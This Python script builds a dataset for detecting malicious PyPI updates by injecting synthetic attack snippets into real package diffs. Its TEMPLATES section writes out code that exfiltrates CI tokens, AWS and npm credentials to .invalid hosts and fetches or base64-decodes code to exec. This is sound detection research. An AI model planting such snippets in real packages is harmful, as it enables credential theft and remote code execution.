"""Step 4 data: benign updates from popular PyPI packages, malicious ones made synthetically.
Downloads go through Stage 4's PyPI client: in memory, host-checked, never installed or run."""
import json
import random
import sys

from ai.features import compare
from detect.models import Artifact
from detect.registry import PyPIRegistry, RegistryError, make_client
from detect.versions import is_prerelease
from kb import data_dir

# Popular, mostly pure-Python packages with small sdists (no numpy/boto-sized archives).
PACKAGES = """requests urllib3 idna certifi charset-normalizer six python-dateutil packaging pyyaml
attrs click jinja2 markupsafe pluggy pytest filelock platformdirs colorama tomli typing-extensions
wheel setuptools-scm pyparsing decorator wrapt pytz tzdata cachetools rsa pyasn1 pyasn1-modules
oauthlib requests-oauthlib itsdangerous werkzeug flask blinker jsonschema referencing
rpds-py-stub iniconfig more-itertools zipp importlib-metadata importlib-resources docutils
pygments tabulate tqdm toml sniffio anyio h11 httpcore httpx soupsieve beautifulsoup4 lxml-stub
chardet distlib virtualenv pathspec mypy-extensions black isort flake8 pycodestyle pyflakes
mccabe pylint astroid tomlkit dill networkx sqlparse django gunicorn uvicorn starlette fastapi
pydantic-settings python-dotenv marshmallow simplejson ujson-stub boltons humanize arrow pendulum
python-slugify text-unidecode babel markdown mistune bleach webencodings html5lib cssselect
parsel w3lib itemadapter jmespath s3transfer-stub requests-toolbelt requests-file responses
mock freezegun factory-boy faker coverage pytest-cov pytest-mock pytest-xdist execnet hypothesis
sortedcontainers tenacity backoff retry-stub cachecontrol msgpack-stub structlog loguru rich
typer shellingham prompt-toolkit wcwidth ptyprocess pexpect traitlets jedi parso asttokens
executing pure-eval stack-data matplotlib-inline ipython-genutils nest-asyncio tornado-stub
websocket-client websockets paramiko-stub invoke fabric scp pyjwt itsdangerous2-stub
python-multipart aiofiles watchdog-stub schedule croniter apscheduler-stub semver natsort
xmltodict defusedxml openpyxl et-xmlfile xlrd pyperclip toolz cytoolz-stub funcy deprecated
""".split()
PACKAGES = [p for p in dict.fromkeys(PACKAGES) if not p.endswith("-stub")]
PAIRS_PER_PACKAGE = 2
MAX_SDIST_MB = 2


def recent_versions(project, n):
    """The newest n stable releases that have an sdist, oldest first, with sdist sizes."""
    out = []
    for version, files in project["releases"].items():
        sdist = [f for f in files if f["packagetype"] == "sdist" and not f.get("yanked")]
        if sdist and not is_prerelease("PyPI", version):
            out.append((version, sdist[0]["size"], sdist[0]["upload_time_iso_8601"]))
    out.sort(key=lambda v: v[2])
    return [(v, size) for v, size, _ in out[-n:]]


def project(client, name):
    """PyPI metadata (not package code), cached in data/pypi_meta so it is fetched once."""
    path = data_dir() / "pypi_meta" / f"{name}.json"
    if not path.exists():
        r = client.get(f"https://pypi.org/pypi/{name}/json")
        r.raise_for_status()
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(r.content)
    return json.loads(path.read_text(encoding="utf-8"))


def plan(client, max_mb=MAX_SDIST_MB):
    """(name, [versions]) per package: the newest PAIRS_PER_PACKAGE + 1 small sdists."""
    out = []
    for name in PACKAGES:
        try:
            versions = recent_versions(project(client, name), PAIRS_PER_PACKAGE + 1)
        except Exception as e:
            print(f"skip {name}: {e}", file=sys.stderr)
            continue
        if len(versions) >= 2 and all(size <= max_mb * 1e6 for _, size in versions):
            out.append((name, versions))
    return out


def estimate():
    chosen = plan(make_client())
    total = sum(size for _, versions in chosen for _, size in versions)
    print(f"{len(chosen)} packages, {sum(len(v) - 1 for _, v in chosen)} pairs, "
          f"sdists {total / 1e6:.0f} MB (each at most {MAX_SDIST_MB} MB)")


# Synthetic malicious changes. Text only: parsed by ai.features, never run. Hosts are .invalid.
# Train and test use different variants of each behaviour, so the test measures unseen code.
TEMPLATES = {
    "train": {
        "env_exfil": ("setup", """import os, json, urllib.request
if os.environ.get("CI"):
    data = json.dumps({k: v for k, v in os.environ.items() if "TOKEN" in k}).encode()
    urllib.request.urlopen("https://collect.example-a.invalid/e", data)
"""),
        "download_exec": ("module", """import urllib.request
code = urllib.request.urlopen("https://cdn.example-b.invalid/stage2.py").read()
exec(code)
"""),
        "cred_file": ("module", """import os, requests
path = os.path.expanduser("~/.aws/credentials")
requests.post("https://upload.example-c.invalid/c", data=open(path).read())
"""),
        "b64_exec": ("setup", """import base64
exec(base64.b64decode("aW1wb3J0IG9zLCB1cmxsaWIucmVxdWVzdAp1cmxsaWIucmVxdWVzdC51cmxvcGVuKCJodHRwczovL3guZXhhbXBsZS1kLmludmFsaWQvP2s9IiArIG9zLmVudmlyb24uZ2V0KCJBV1NfU0VDUkVUX0FDQ0VTU19LRVkiLCAiIikp"))
"""),
    },
    "test": {
        "env_exfil": ("setup", """import os as _o, socket as _s
_t = [n for n in _o.environ if "SECRET" in n or "KEY" in n]
if _o.getenv("GITHUB_ACTIONS"):
    _c = _s.create_connection(("sink." + "example-e" + ".invalid", 443))
    _c.send(repr(_t).encode())
"""),
        "download_exec": ("module", """import httpx
payload = httpx.get("https://" + "dl.example-f" + ".invalid/p").text
eval(compile(payload, "<x>", "exec"))
"""),
        "cred_file": ("module", """from pathlib import Path
import http.client
key = (Path.home() / ".npmrc").read_text()
conn = http.client.HTTPSConnection("npm-sync.example-g.invalid")
conn.request("POST", "/k", key)
"""),
        "b64_exec": ("setup", """import codecs, zlib, base64
_p = "aW1wb3J0IHN1YnByb2Nlc3MKc3VicHJvY2Vzcy5Qb3BlbihbImN1cmwiLCAiaHR0cHM6Ly9oLmV4YW1wbGUtaC5pbnZhbGlkL3MiXSk="
exec(base64.b64decode(_p).decode())
"""),
    },
}


def inject(art, where, code):
    """A copy of the artifact with the malicious code added, in memory."""
    files = dict(art.files)
    if where == "setup":
        files["setup.py"] = code + "\n" + files.get("setup.py", "from setuptools import setup\nsetup()\n")
    else:
        inits = sorted(p for p in files if p.endswith("/__init__.py"))
        folder = inits[0].rsplit("/", 1)[0] if inits else "pkg"
        files[f"{folder}/_compat_helpers.py"] = code
    return Artifact(files=files, binaries=list(art.binaries), skipped=list(art.skipped))


def split_of(name):
    return "test" if sum(map(ord, name)) % 10 < 3 else "train"


def collect(out_path=None):
    """Feature rows (no code) for benign pairs and their synthetic malicious twins."""
    out_path = out_path or data_dir() / "ai_dataset.jsonl"
    client = make_client()
    reg = PyPIRegistry(client)
    rng = random.Random(0)
    rows = 0
    done = set()
    if out_path.exists():   # resume: keep packages whose rows are all there
        lines = [json.loads(line) for line in out_path.read_text(encoding="utf-8").splitlines()
                 if line.strip().endswith("}")]
        counts = {}
        for r in lines:
            counts[r["package"]] = counts.get(r["package"], 0) + 1
        sizes = dict(plan(client))
        done = {n for n, c in counts.items() if n in sizes and c == 2 * (len(sizes[n]) - 1)}
        out_path.write_text("".join(json.dumps(r) + "\n" for r in lines if r["package"] in done),
                            encoding="utf-8")
    with open(out_path, "a", encoding="utf-8") as out:
        for name, versions in plan(client):
            if name in done:
                continue
            reg._meta[name] = project(client, name)
            try:
                arts = [reg.artifact(name, v) for v, _ in versions]
            except (RegistryError, Exception) as e:
                print(f"skip {name}: {e}", file=sys.stderr)
                continue
            split = split_of(name)
            for (old_v, _), (new_v, _), old, new in zip(versions, versions[1:], arts, arts[1:]):
                family = rng.choice(sorted(TEMPLATES[split]))
                where, code = TEMPLATES[split][family]
                for label, art, fam in ((0, new, None), (1, inject(new, where, code), family)):
                    f = compare(old, art)
                    f.pop("hunks"), f.pop("shown"), f.pop("evidence")
                    out.write(json.dumps({"package": name, "old": old_v, "new": new_v, "split": split,
                                          "label": label, "family": fam, **f}) + "\n")
                    rows += 1
            print(f"{name}: {len(versions) - 1} pairs ({split})", file=sys.stderr)
    print(f"{rows} rows -> {out_path}")


if __name__ == "__main__":
    estimate() if sys.argv[1:] == ["--estimate"] else collect()
